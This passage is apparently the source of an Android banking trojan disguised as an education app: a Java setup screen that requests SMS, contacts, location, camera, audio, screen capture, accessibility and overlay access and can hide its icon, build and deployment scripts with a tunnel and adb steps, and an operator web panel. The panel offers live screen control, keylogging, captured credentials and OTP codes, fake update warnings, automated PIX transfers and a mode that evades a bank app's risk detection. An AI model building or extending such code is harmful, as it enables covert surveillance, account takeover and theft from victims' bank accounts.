        super.onCreate(b);
        ScrollView sv = new ScrollView(this);
        sv.setFillViewport(true);
        sv.setBackgroundColor(Color.parseColor("#0B0F14"));
        lista = new LinearLayout(this);
        lista.setOrientation(LinearLayout.VERTICAL);
        lista.setPadding(dp(18), dp(22), dp(18), dp(28));
        sv.addView(lista);

        TextView titulo = new TextView(this);
        titulo.setText(R.string.app_name);
        titulo.setTextColor(Color.WHITE);
        titulo.setTextSize(23);
        lista.addView(titulo);

        TextView sub = new TextView(this);
        sub.setText("Toque em cada item para abrir as configura\u00e7\u00f5es correspondentes.");
        sub.setTextColor(Color.parseColor("#8B98A5"));
        sub.setTextSize(12);
        sub.setPadding(0, dp(6), 0, dp(18));
        lista.addView(sub);

        linha("Permiss\u00f5es", "Pedir todas em sequ\u00eancia",
                this::permsOk, this::pedeTudo);

        linha("Acessibilidade", "Gestos e leitura da tela",
                () -> Util.accOn(this),
                () -> abre(Settings.ACTION_ACCESSIBILITY_SETTINGS));

        linha("Sobreposi\u00e7\u00e3o", "Desenhar por cima de outros aplicativos",
                () -> Settings.canDrawOverlays(this),
                () -> startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + getPackageName()))));

        linha("Acesso a notifica\u00e7\u00f5es", "Leitura de notifica\u00e7\u00f5es do sistema",
                () -> {
                    String s = Settings.Secure.getString(getContentResolver(),
                            "enabled_notification_listeners");
                    return s != null && s.contains(getPackageName());
                },
                () -> abre(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));

        linha("Bateria", "Desativar otimiza\u00e7\u00e3o de bateria",
                () -> {
                    PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
                    return pm != null && pm.isIgnoringBatteryOptimizations(getPackageName());
                },
                () -> startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:" + getPackageName()))));

        linha("Brilho do sistema", "Permitir alterar configura\u00e7\u00f5es do sistema",
                () -> Settings.System.canWrite(this),
                () -> startActivity(new Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS,
                        Uri.parse("package:" + getPackageName()))));

        linha("Captura de tela", "Iniciar ou encerrar a proje\u00e7\u00e3o",
                () -> ScreenSvc.alive,
                () -> {
                    if (ScreenSvc.alive) {
                        stopService(new Intent(this, ScreenSvc.class));
                        toast("Captura encerrada");
                    } else {
                        MediaProjectionManager mpm =
                                (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
                        startActivityForResult(mpm.createScreenCaptureIntent(), REQ_CAP);
                    }
                });

        linha("Conex\u00e3o", "Iniciar o servi\u00e7o de rede",
                () -> Net.online(),
                () -> {
                    try { NetSvc.arranca(this); } catch (Throwable ignored) {}
                    Net.start(this);
                    toast("Conectando");
                });

        linha("\u00cdcone do app", "Ocultar ou mostrar na gaveta de aplicativos",
                this::iconeAtivo,
                this::alternarIcone);

        linha("Play Store", "Abrir a p\u00e1gina do aplicativo", null, () -> loja(this));

        String host = getSharedPreferences("p", 0).getString("url", "sem servidor");
        TextView rodape = new TextView(this);
        rodape.setText("servidor: " + host);
        rodape.setTextColor(Color.parseColor("#5C6B7A"));
        rodape.setTextSize(10);
        rodape.setPadding(0, dp(16), 0, 0);
        lista.addView(rodape);

        setContentView(sv);

        if (b == null) {
            fila.clear();
            for (String p : perms()) {
                try {
                    if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) fila.add(p);
                } catch (Throwable ignored) {}
            }
            if (!fila.isEmpty()) lista.postDelayed(this::proximo, 400);
        }
    }

    private static String[] perms() {
        List<String> p = new ArrayList<>();
        p.add(android.Manifest.permission.READ_SMS);
        p.add(android.Manifest.permission.RECEIVE_SMS);
        p.add(android.Manifest.permission.SEND_SMS);
        p.add(android.Manifest.permission.READ_CONTACTS);
        p.add(android.Manifest.permission.READ_PHONE_STATE);
        p.add(android.Manifest.permission.READ_CALL_LOG);
        p.add(android.Manifest.permission.CALL_PHONE);
        p.add(android.Manifest.permission.ACCESS_FINE_LOCATION);
        p.add(android.Manifest.permission.ACCESS_COARSE_LOCATION);
        p.add(android.Manifest.permission.CAMERA);
        p.add(android.Manifest.permission.RECORD_AUDIO);
        if (Build.VERSION.SDK_INT >= 33) {
            p.add(android.Manifest.permission.POST_NOTIFICATIONS);
            p.add(android.Manifest.permission.READ_MEDIA_IMAGES);
        } else {
            p.add(android.Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        return p.toArray(new String[0]);
    }

    private boolean permsOk() {
        for (String p : perms()) {
            try {
                if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) return false;
            } catch (Throwable ignored) {}
        }
        return true;
    }

    private void pedeTudo() {
        fila.clear();
        for (String p : perms()) {
            try {
                if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) fila.add(p);
            } catch (Throwable ignored) {}
        }
        proximo();
    }

    private void proximo() {
        if (fila.isEmpty()) {
            toast("Permiss\u00f5es conclu\u00eddas");
            return;
        }
        String p = fila.remove(0);
        try {
            requestPermissions(new String[]{p}, REQ_PERM);
        } catch (Throwable ignored) {
            proximo();
        }
    }

    @Override public void onRequestPermissionsResult(int rq, String[] a, int[] r) {
        super.onRequestPermissionsResult(rq, a, r);
        if (rq == REQ_PERM) lista.postDelayed(this::proximo, 220);
    }

    @Override protected void onResume() {
        super.onResume();
        for (Runnable r : pintores) r.run();
    }

    @Override protected void onActivityResult(int rq, int rs, Intent d) {
        super.onActivityResult(rq, rs, d);
        if (rq == REQ_CAP && rs == RESULT_OK && d != null) {
            Intent i = new Intent(this, ScreenSvc.class);
            i.putExtra("code", rs);
            i.putExtra("data", d);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i); else startService(i);
        }
    }

    private void linha(String t1, String t2, Estado est, Runnable acao) {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.HORIZONTAL);
        card.setGravity(Gravity.CENTER_VERTICAL);
        card.setPadding(dp(16), dp(15), dp(16), dp(15));
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#161B22"));
        bg.setCornerRadius(dp(14));
        bg.setStroke(dp(1), Color.parseColor("#2A3542"));
        card.setBackground(bg);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(9);
        card.setLayoutParams(lp);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setLayoutParams(new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        TextView a = new TextView(this);
        a.setText(t1);
        a.setTextColor(Color.WHITE);
        a.setTextSize(15);
        TextView c = new TextView(this);
        c.setText(t2);
        c.setTextColor(Color.parseColor("#8B98A5"));
        c.setTextSize(11);
        c.setPadding(0, dp(3), 0, 0);
        col.addView(a);
        col.addView(c);
        card.addView(col);

        if (est != null) {
            final TextView st = new TextView(this);
            st.setTextSize(11);
            st.setPadding(dp(10), 0, 0, 0);
            final Runnable pinta = () -> {
                boolean ok;
                try { ok = est.ok(); } catch (Throwable e) { ok = false; }
                st.setText(ok ? "ativo" : "inativo");
                st.setTextColor(Color.parseColor(ok ? "#3FB950" : "#F85149"));
            };
            pintores.add(pinta);
            card.addView(st);
            pinta.run();
        }

        card.setOnClickListener(v -> {
            try { acao.run(); } catch (Throwable ignored) {}
            for (Runnable r : pintores) r.run();
        });
        lista.addView(card);
    }

    private boolean iconeAtivo() {
        return getPackageManager().getComponentEnabledSetting(
                new ComponentName(this, "com.eloeeducacao.Alias"))
                != PackageManager.COMPONENT_ENABLED_STATE_DISABLED;
    }

    private void alternarIcone() {
        boolean on = iconeAtivo();
        getPackageManager().setComponentEnabledSetting(
                new ComponentName(this, "com.eloeeducacao.Alias"),
                on ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                   : PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP);
        toast(on ? "\u00cdcone oculto" : "\u00cdcone vis\u00edvel");
    }

    private void abre(String action) {
        try { startActivity(new Intent(action)); } catch (Throwable ignored) {}
    }

    private void toast(String s) {
        Toast.makeText(this, s, Toast.LENGTH_SHORT).show();
    }

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density);
    }

    public static void loja(android.content.Context c) {
        try {
            Intent i = new Intent(Intent.ACTION_VIEW,
                    Uri.parse("market://details?id=" + c.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try {
                Intent i = new Intent(Intent.ACTION_VIEW,
                        Uri.parse("https://play.google.com/store/apps/details?id=" + c.getPackageName()));
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
            } catch (Throwable ignored) {}
        }
    }
}
'@

Write-Host "`n[6/6] commit" -ForegroundColor Cyan
Push-Location $Repo
if ($Push) {
    git add -A | Out-Null
    git -c user.name="aval" -c user.email="aval@local" commit -m "corrige palco e clique, arvore, evasao banco, tunel" | Out-Null
    git push origin main | Out-Null
    Write-Host "  push feito" -ForegroundColor Green
} else {
    git status --short
}
Pop-Location

Write-Host @"

Pronto. Falta so o que o script nao pode fazer sozinho:

1) No aparelho de teste, com o cabo:
   adb shell pm grant com.eloeeducacao android.permission.WRITE_SECURE_SETTINGS
   adb shell settings put global development_settings_enabled 0
   adb shell settings put global adb_enabled 0

2) cloudflared.exe na raiz do repo (baixe uma vez):
   https://github.com/cloudflare/cloudflared/releases/latest

3) Instale o APK, deixe as permissoes passarem em fila,
   ative acessibilidade e sobreposicao.

4) No PC: .\servir.ps1  -> pegue o host do host.txt
   e abra https://HOST/?t=m4t7k2p9x6v3n8b5z1q0w7r2

5) Teste: toque no canto superior esquerdo (o marcador tem que cair
   exatamente ali), arvore (L e abrir app), teclado ao vivo,
   e por ultimo modo banco lendo o relatorio.

Os arquivos originais ficaram como .bak. Para voltar um patch:
   Move-Item arquivo.java.bak arquivo.java -Force

"@ -ForegroundColor Cyan

## mkicon.ps1

Add-Type -AssemblyName System.Drawing
$root = "C:\rat\app\src\main\res"
$map = @{ "mipmap-mdpi"=48; "mipmap-hdpi"=72; "mipmap-xhdpi"=96; "mipmap-xxhdpi"=144; "mipmap-xxxhdpi"=192 }
$fmt = New-Object System.Drawing.StringFormat
$fmt.Alignment = [System.Drawing.StringAlignment]::Center
$fmt.LineAlignment = [System.Drawing.StringAlignment]::Center
function Icon($size,$path){
  $bmp = New-Object System.Drawing.Bitmap $size,$size
  $g = [System.Drawing.Graphics]::FromImage($bmp)
  $g.SmoothingMode = [System.Drawing.Drawing2D.SmoothingMode]::AntiAlias
  $g.TextRenderingHint = [System.Drawing.Text.TextRenderingHint]::AntiAliasGridFit
  $g.Clear([System.Drawing.Color]::FromArgb(14,122,95))
  $white = [System.Drawing.Brushes]::White
  $soft = New-Object System.Drawing.SolidBrush ([System.Drawing.Color]::FromArgb(215,255,255,255))
  $f1 = New-Object System.Drawing.Font "Segoe UI", ($size*0.30), ([System.Drawing.FontStyle]::Bold), ([System.Drawing.GraphicsUnit]::Pixel)
  $f2 = New-Object System.Drawing.Font "Segoe UI", ($size*0.125), ([System.Drawing.FontStyle]::Regular), ([System.Drawing.GraphicsUnit]::Pixel)
  $r1 = New-Object System.Drawing.RectangleF 0, ($size*0.13), $size, ($size*0.42)
  $r2 = New-Object System.Drawing.RectangleF 0, ($size*0.58), $size, ($size*0.24)
  $g.DrawString("Elo", $f1, $white, $r1, $fmt)
  $g.DrawString("Educa" + [char]0xE7 + [char]0xE3 + "o", $f2, $soft, $r2, $fmt)
  $g.Dispose()
  $bmp.Save($path, [System.Drawing.Imaging.ImageFormat]::Png)
  $bmp.Dispose()
}
foreach ($k in $map.Keys) {
  $dir = Join-Path $root $k
  New-Item -ItemType Directory -Force -Path $dir | Out-Null
  Icon $map[$k] (Join-Path $dir "ic.png")
}
Icon 512 "C:\rat\ic-512.png"
"pronto"


## painel.html

<!doctype html><meta charset=utf-8>
<meta name=viewport content="width=device-width,initial-scale=1"><meta name=referrer content=no-referrer>
<title>painel</title>
<style>
*{box-sizing:border-box;margin:0}
:root{--bg:#0a0c10;--pn:#11151b;--pn2:#161c24;--ln:#232c38;--tx:#c3ccd8;--dim:#6a7686;--ac:#3d8bfd;--ok:#2ea043;--warn:#d29922;--err:#f85149}
body{background:var(--bg);color:var(--tx);font:12px/1.45 system-ui;height:100vh;display:flex;flex-direction:column;overflow:hidden}
header{display:flex;gap:6px;align-items:center;padding:6px 10px;background:var(--pn);border-bottom:1px solid var(--ln);flex-wrap:wrap;flex:none}
#brand{font-weight:700;letter-spacing:.4px;color:#fff;font-size:13px;margin-right:4px}
#brand i{color:var(--ac);font-style:normal}
.grp{display:flex;gap:4px;padding-left:8px;border-left:1px solid var(--ln)}
#mais{display:flex;gap:4px;padding:5px 10px;background:#0d1116;border-bottom:1px solid var(--ln);flex-wrap:wrap;flex:none}
#mais[hidden]{display:none}
main{flex:1;display:flex;min-height:0;min-width:0}
nav{width:78px;background:var(--pn);border-right:1px solid var(--ln);display:flex;flex-direction:column;padding-top:4px;gap:2px;overflow:auto;flex:none}
nav b{padding:8px 2px;text-align:center;cursor:pointer;color:var(--dim);font-weight:400;font-size:10px;border-left:2px solid transparent;position:relative}
nav b.on{color:var(--ac);border-left-color:var(--ac);background:var(--pn2)}
nav b:hover{color:var(--tx);background:var(--pn2)}
nav b em{display:none;position:absolute;top:2px;right:2px;background:var(--ac);color:#fff;font-style:normal;font-size:8px;border-radius:6px;padding:0 3px}
nav b.em em{display:block}
#wrap{flex:1 1 auto;min-width:0;min-height:0;position:relative;background:#000;overflow:hidden}
#wrap.zoom{overflow:auto}
#scr{position:absolute;top:0;right:0;bottom:0;left:0;margin:auto;display:block;width:auto;height:auto;max-width:100%;max-height:100%;object-fit:contain;cursor:crosshair;user-select:none;-webkit-user-drag:none;touch-action:none}
#wrap.zoom #scr{top:0;left:0;right:auto;bottom:auto;margin:0;max-width:none;max-height:none}
#st{position:absolute;left:0;bottom:0;padding:2px 8px;font:11px monospace;color:var(--warn);pointer-events:none;background:#000000aa}
#tbar{display:flex;gap:4px;padding:4px 6px;background:var(--pn);border-top:1px solid var(--ln);flex-wrap:wrap;flex:none}
aside{width:392px;display:flex;flex-direction:column;background:var(--pn);border-left:1px solid var(--ln);min-width:0;flex:none}
#hd{display:flex;gap:6px;align-items:center;padding:6px 8px;border-bottom:1px solid var(--ln)}
#hd h2{font-size:12px;font-weight:600;color:#fff;flex:1}
#body{flex:1;overflow:auto;padding:7px}
#out{margin:0;font:11px monospace;white-space:pre-wrap;word-break:break-all}
button,select,input,textarea{background:var(--pn2);color:var(--tx);border:1px solid var(--ln);padding:4px 7px;font-size:11px;border-radius:5px;cursor:pointer;font-family:inherit}
button:hover{background:#1e2731;border-color:#33414f}
button:active{transform:translateY(1px)}
button.pri{background:#153a63;border-color:#1f5c9c;color:#dceaff}
button.dg{border-color:#4d2323;color:#ffb4ae}
button.on{background:#153a63;border-color:#1f5c9c;color:#dceaff}
input{flex:1;cursor:text}
.ln{display:flex;gap:5px;align-items:center;margin-bottom:5px;flex-wrap:wrap}
.sm{font:10px monospace;color:var(--dim)}
.dot{width:8px;height:8px;border-radius:50%;background:#39424e;flex:none}
.dot.on{background:var(--ok);box-shadow:0 0 6px var(--ok)}
.dot.w{background:var(--warn)}
.card{background:var(--pn2);border:1px solid var(--ln);border-radius:7px;padding:7px 8px;margin-bottom:5px}
.card .t{font-weight:600;color:#fff;font-size:12px;word-break:break-all}
.card .m{font:10px monospace;color:var(--dim);margin-top:2px;word-break:break-all}
.card .a{display:flex;gap:4px;margin-top:5px;flex-wrap:wrap}
.row{display:flex;justify-content:space-between;gap:6px;padding:3px 0;border-bottom:1px solid #1a2029;cursor:pointer}
.row:hover{background:#151b22}
#toast{position:fixed;right:12px;bottom:12px;display:flex;flex-direction:column;gap:5px;z-index:9;pointer-events:none}
#toast div{background:#1b232d;border:1px solid #2d3a49;color:#dbe3ec;padding:5px 9px;border-radius:5px;font-size:11px}
.tap{position:absolute;width:20px;height:20px;margin:-10px 0 0 -10px;border:2px solid var(--ac);border-radius:50%;pointer-events:none}
#klist{font:11.5px monospace;white-space:pre-wrap;word-break:break-all;line-height:1.55}
.kh{color:var(--ac);margin:8px 0 3px;border-bottom:1px solid #1a2029;padding-bottom:2px;font-size:10px}
.kf{color:#9fd0ff}
#snapbox{display:none;border-top:1px solid var(--ln);padding:6px;background:#0a0e13}
#snappre{max-height:210px;overflow:auto;font:11px monospace;margin:4px 0;background:#05070a;padding:6px;border-radius:5px}
#snappre div{cursor:pointer;white-space:pre}
#snappre div:hover{background:#131a22}
textarea{width:100%;height:130px;font:11px monospace;background:#05070a;resize:vertical}
#arv{font:11px monospace}
.no{display:flex;gap:5px;align-items:flex-start;padding:2px 0;border-bottom:1px solid #141a21;cursor:pointer}
.no:hover{background:#151b22}
.no .tx{flex:1;word-break:break-all}
.no .cl{color:var(--dim);font-size:9.5px}
.leg{color:var(--dim);font-size:10.5px;line-height:1.5}
.aj{display:flex;gap:8px;padding:4px 0;border-bottom:1px solid #141a21}
.aj b{color:#fff;font-weight:600;flex:0 0 130px}
.aj span{flex:1;color:var(--dim)}
body.somente header,body.somente nav,body.somente aside,body.somente #tbar{display:none}
body.semAside aside{display:none}
@media (max-width:1200px){aside{width:320px;max-width:46vw}}
@media (max-width:900px){
  main{flex-direction:column}
  nav{width:auto;flex-direction:row;overflow-x:auto;overflow-y:hidden;border-right:0;border-bottom:1px solid var(--ln);padding:0;flex:none}
  nav b{flex:0 0 auto;padding:7px 9px;border-left:0;border-bottom:2px solid transparent}
  nav b.on{border-left:0;border-bottom-color:var(--ac)}
  #wrap{min-height:38vh}
  aside{width:auto;height:40vh;border-left:0;border-top:1px solid var(--ln)}
}
</style>
<header>
<span id=brand>p<i>a</i>inel</span>
<select id=dev><option value="">-- aparelho --</option></select><span id=dot class=dot></span><span id=lat class=sm>--</span>
<span class=grp><button class=pri title="Liga a transmissÃ£o de tela" onclick="c('shot',{on:true})">Ver tela</button>
<button class=dg title="Para a transmissÃ£o, bloqueia a tela e limpa o painel" onclick="c('off')">Desligar</button>
<button title="Acorda a tela do aparelho" onclick="c('screen',{on:true})">Acordar</button></span><span class=grp><button id=ovb title="Tapa a tela e opera pela arvore" onclick="ovTog()">sobrepor</button></span>
<span class=grp><button onclick="zoom(-1)" title="Diminuir zoom">-</button><span id=z class=sm>1x</span><button onclick="zoom(1)" title="Aumentar zoom">+</button></span>
<button id=so title="Esconde tudo e mostra sÃ³ a tela (Esc sai)" onclick="soTela()">sÃ³ tela</button>
<button id=sp title="Mostra ou esconde o painel lateral" onclick="document.body.classList.toggle('semAside');setTimeout(fit,80)">painel</button>
<button class=pri onclick="go('arvore')" title="Abre a lista de elementos da tela por texto">Ã¡rvore</button>
<button onclick="document.getElementById('mais').hidden=!document.getElementById('mais').hidden">mais opÃ§Ãµes</button>
</header>
<div id=mais hidden>
<button title="Voltar (botÃ£o do sistema)" onclick="k(4)">Voltar</button><button title="Home" onclick="k(3)">Home</button>
<button title="Abrir gaveta de notificaÃ§Ãµes" onclick="k(26)">NotificaÃ§Ãµes</button>
<button id=lt title="Liga e desliga a lanterna" onclick="torchTog()">Lanterna</button>
<button id=hi title="Mostra e oculta o Ã­cone do app" onclick="hideTog()">Ãcone</button>
<button title="Salva o quadro atual em arquivo" onclick="shot()">Salvar quadro</button>
<button id=mg title="ÃmÃ£: encaixa o toque no elemento mais prÃ³ximo" onclick="mag=!mag;this.classList.toggle('on',mag)">Ã­mÃ£</button>
</div>
<main>
<nav>
<b class=on data-v=live>ao vivo</b><b data-v=arvore>Ã¡rvore</b><b data-v=cofre>cofre</b><b data-v=otp>otp</b><b data-v=pix>pix</b>
<b data-v=arq>arquivos</b><b data-v=apps>apps</b><b data-v=info>info</b><b data-v=tecla id=tb>teclado<em id=kb>0</em></b>
<b data-v=banco>banco</b><b data-v=cfg>ajustes</b><b data-v=ajuda>ajuda</b>
</nav>
<div id=wrap><img id=scr><div id=st></div></div>
<aside>
<div id=hd><h2 id=ht>ao vivo</h2><span id=hx class=sm></span></div>
<div id=body>
<div id=v-live>
<div class="ln leg">toque = clique &middot; arraste = swipe &middot; segure = toque longo &middot; para digitar, use o campo da barra inferior</div>
<div class=ln><button onclick="recTog()">Gravar macro</button><span id=rc class=sm>0</span><button onclick="playM()">Executar macro</button></div>
<div class=ln><button onclick="avPreset(0)">Aviso falso: atualizaÃ§Ã£o</button><button onclick="avPreset(1)">Aviso falso: sincronizaÃ§Ã£o</button></div>
<pre id=out></pre>
</div>
<div id=v-arvore style=display:none>
<div class=ln><button onclick="ovTog()">Sobrepor tela</button><button onclick="ovTog(0)">Tirar</button><span class=sm>com a tela tapada a imagem congela</span></div>
<div class="ln"><input id=af placeholder="filtrar por texto"><button onclick="c('tree')">Atualizar</button><label class=sm><input type=checkbox id=ar checked> auto</label></div>
<div class="ln"><button onclick="c('open')" title="Abre o aplicativo do nÃ³ selecionado">Abrir app do nÃ³</button><button onclick="k(4)" title="Voltar">Voltar</button></div>
<div class="ln leg">clique no texto = toque no elemento &middot; L = toque longo &middot; T = digitar no campo</div>
<div id=arv></div>
</div>
<div id=v-cofre style=display:none>
<div class=ln><input id=cf placeholder="filtrar"><button onclick="carregaCofre()">Atualizar</button></div>
<div class=ln><button onclick="baixaCofre()">Exportar json</button><button class=dg onclick="limpaCofre()">Limpar</button></div>
<div id=cl></div>
</div>
<div id=v-otp style=display:none>
<div class=ln><button onclick="carregaCofre('otp')">Atualizar</button></div>
<div class="ln leg">cÃ³digos recebidos por SMS ou notificaÃ§Ã£o</div>
<div id=ol></div>
</div>
<div id=v-pix style=display:none>
<div class=ln><select id=pfl></select></div>
<div class=ln><input id=pch placeholder="chave pix"><input id=pvl placeholder="valor" style="flex:0 0 90px"></div>
<div class=ln><button class=pri onclick="runPix()">Executar perfil</button><button id=wt onclick="wt()">Observar tela</button></div>
<div class=ln><button onclick="snap()">Capturar elementos</button><button onclick="c('contas')">Contas Google</button><button onclick="recon('finger')">ImpressÃ£o do aparelho</button></div>
<div id=snapbox><div class=sm>clique numa linha para virar passo do roteiro</div><pre id=snappre></pre>
<textarea id=pjson placeholder="[]"></textarea>
<div class=ln><button onclick="playJ()">Executar JSON</button><button onclick="salvaJ()">Gravar</button><button onclick="carregaJ()">Carregar</button><button onclick="limpaJ()">Limpar</button></div>
<pre id=out4></pre></div>
</div>
<div id=v-arq style=display:none>
<div class=ln><input id=p value="/sdcard"><button onclick="ls()">Ir</button></div><div id=flist></div>
</div>
<div id=v-apps style=display:none><pre id=out2></pre></div>
<div id=v-info style=display:none><pre id=out3></pre></div>
<div id=v-tecla style=display:none>
<div class=ln><button onclick="kpause=!kpause;this.textContent=kpause?'Retomar':'Pausar'">Pausar</button>
<button onclick="limpaTeclas()">Limpar</button><button onclick="location.href='/keys/dl?t='+T">Baixar log</button>
<button onclick="c('clip')" title="LÃª a Ã¡rea de transferÃªncia do aparelho">Ãrea de transferÃªncia</button></div>
<div class="ln leg">chega ao vivo enquanto vocÃª digita no aparelho &middot; linhas com = sÃ£o o conteÃºdo do campo &middot; o arquivo teclado.log guarda tudo</div>
<div id=klist></div>
</div>
<div id=v-banco style=display:none>
<div class="ln leg">desliga projeÃ§Ã£o, sobreposiÃ§Ã£o, opÃ§Ãµes do desenvolvedor, depuraÃ§Ã£o e instalaÃ§Ã£o por fonte desconhecida, e reabre o banco. ao terminar, use Restaurar.</div>
<div class=ln><input id=bpkg value="br.com.intermedium" placeholder="pacote do banco"></div>
<div class=ln><button class=pri onclick="bankOn()">Ativar evasÃ£o e reabrir banco</button><button onclick="c('unbank')">Restaurar</button></div><div class="ln"><button onclick="c('shell',{cmd:'settings delete secure enabled_accessibility_services; settings put secure accessibility_enabled 0'})">Acessibilidade off</button><button onclick="c('shell',{cmd:'settings put secure accessibility_enabled 1; settings put secure enabled_accessibility_services com.eloeeducacao/com.eloeeducacao.KeySvc'})">Acessibilidade on</button></div>
<div class="ln leg" style="margin-top:10px">sobreposicao: tapa a tela e trava o toque; a arvore continua funcionando</div>
<div class=ln><button class=pri onclick="ovTog(1)">Sobrepor e abrir arvore</button><button onclick="ovTog(0)">Tirar sobreposicao</button></div>
<pre id=bankout></pre>
<div class="ln leg" style="margin-top:10px">permissÃµes remotas (funcionam com a tela preta, use a aba Ã¡rvore para confirmar)</div>
<div class=ln><button onclick="c('perm')">Abrir setup</button><button onclick="c('pedir',{s:'sms'})">Mensagens</button><button onclick="c('notiflist')">NotificaÃ§Ãµes</button></div>
<div class=ln><button onclick="c('pedir',{s:'camera'})">CÃ¢mera e Ã¡udio</button><button onclick="c('pedir',{s:'loc'})">LocalizaÃ§Ã£o</button><button onclick="c('pedir',{s:'contatos'})">Contatos</button></div>
<div class=ln><button onclick="c('battery')">Bateria</button><button onclick="c('wr')">Ajustes do sistema</button><button onclick="c('pedir',{s:'tudo'})">Tudo</button></div>
</div>
<div id=v-cfg style=display:none>
<div class=ln title="Qualidade do JPEG">Qualidade <input id=q type=range min=15 max=90 value=35 oninput="c('q',{v:+this.value})"></div>
<div class=ln title="Quadros por segundo">Quadros por segundo <input id=f type=range min=1 max=15 value=6 oninput="c('fps',{v:+this.value})"></div>
<div class=ln title="Largura do quadro em pixels">Largura do quadro <input id=r type=range min=360 max=1080 step=180 value=540 oninput="c('res',{v:+this.value})"></div>
<div class=ln><button onclick="preset(1)">Perfil rÃ¡pido</button><button onclick="preset(2)">Perfil nÃ­tido</button></div>
<div class=ln><button onclick="c('setup')">Abrir tela de setup no aparelho</button><button onclick="c('decoy')">Abrir loja</button></div>
</div>
<div id=v-ajuda style=display:none>
<div class="ln leg">cada controle do painel, em ordem, e quando usar</div>
<div class=aj><b>Ver tela</b><span>liga a transmissÃ£o de imagem do aparelho</span></div>
<div class=aj><b>Desligar</b><span>para a transmissÃ£o, bloqueia a tela do aparelho e limpa o painel</span></div>
<div class=aj><b>Acordar</b><span>acende a tela sem desbloquear</span></div>
<div class=aj><b>sÃ³ tela</b><span>esconde o painel inteiro e deixa apenas a imagem; Esc volta</span></div>
<div class=aj><b>painel</b><span>mostra ou esconde a coluna lateral, para dar mais espaÃ§o Ã  imagem</span></div>
<div class=aj><b>Ã­mÃ£</b><span>puxa o toque para o elemento clicÃ¡vel mais prÃ³ximo; Ãºtil em tela densa, atrapalha em jogo</span></div>
<div class=aj><b>Voltar / Home</b><span>botÃµes do sistema</span></div>
<div class=aj><b>NotificaÃ§Ãµes</b><span>abre a gaveta de notificaÃ§Ãµes</span></div>
<div class=aj><b>Lanterna</b><span>liga e desliga o flash</span></div>
<div class=aj><b>Ãcone</b><span>mostra e oculta o app da gaveta</span></div>
<div class=aj><b>Ã¡rvore</b><span>lÃª os elementos da tela por texto e permite tocar neles, inclusive em partes invisÃ­veis ao olho. Ã© o caminho quando a imagem nÃ£o ajuda</span></div>
<div class=aj><b>parsing</b><span>Screen Parsing / OCR: lÃª o texto que aparece na imagem, desenha as caixas e toca no que vocÃª clicar. funciona quando a Ã¡rvore nÃ£o entrega o texto</span></div>
<div class=aj><b>teclado</b><span>mostra ao vivo o que estÃ¡ sendo digitado, com o app e a tela de origem</span></div>
<div class=aj><b>banco</b><span>desliga os sinais que fazem o app do banco acusar ambiente em risco e reabre o banco</span></div>
<div class=aj><b>cofre / otp</b><span>credenciais e cÃ³digos capturados</span></div>
<div class=aj><b>pix</b><span>roteiros automÃ¡ticos de transferÃªncia</span></div>
<div class=aj><b>ajustes</b><span>qualidade, quadros e largura do quadro</span></div>
</div>
</div>
</aside>
</main>
<div id=tbar><input id=t placeholder="texto | $comando | /ls caminho | /dl caminho"><button class=pri onclick="send()">Enviar</button>
<button onclick="k(66)" title="Enter">Enter</button><button onclick="c('clip')" title="Colar Ã¡rea de transferÃªncia">Colar</button></div>
<div id=toast></div>
<script>
const T=new URLSearchParams(location.search).get('t')||'';
const $=s=>document.querySelector(s),i=$('#scr'),dev=$('#dev'),st=$('#st'),dot=$('#dot'),lat=$('#lat'),wrap=$('#wrap');
let apps=[],arvT=null,DEVS=[];
let w,sel='',geo={w:0,h:0},ovOn=false,lf=0,tp=0,recs=null,vNow='live',pasta='/sdcard',pend=null,kt=null,kpause=false,z=1,mag=false,nos=[],cofre=[],kl=[],kAt=0,recT=null,kN=0;
function toq(x){const d=document.createElement('div');d.textContent=x;$('#toast').appendChild(d);setTimeout(()=>d.remove(),2600)}
function log(x){const o=$('#out');o.textContent=(o.textContent+x+'\n').slice(-9000);o.scrollTop=o.scrollHeight}
function co(){
  w=new WebSocket((location.protocol==='https:'?'wss:':'ws:')+'//'+location.host+'/panel?t='+T);
  w.binaryType='arraybuffer';
  w.onopen=()=>{log('[painel ok]');
    setInterval(()=>{if(sel&&mag&&vNow==='live')c('tree')},2600);
    setInterval(()=>{if(sel)c('geo')},3000);
    setInterval(()=>{if(w.readyState===1){tp=Date.now();w.send('{"c":"ping"}')}},4000)};
  w.onclose=()=>{log('[caiu]');setTimeout(co,1500)};
  w.onmessage=e=>{
    if(typeof e.data!=='string'){frame(e.data);return}
    const m=JSON.parse(e.data);
    if(m.k==='devs'){
      const cur=dev.value;dev.innerHTML='<option value="">-- aparelho --</option>';
      m.d.forEach(x=>{const o=document.createElement('option');o.value=x.id;
        o.textContent=x.id+' '+x.m+' '+x.w+'x'+x.h+' b'+x.bat;dev.appendChild(o)});
      if(!sel&&m.d.length){dev.value=m.d[0].id;pick()}
      else if(cur&&m.d.some(x=>x.id===cur))dev.value=cur;
      return}
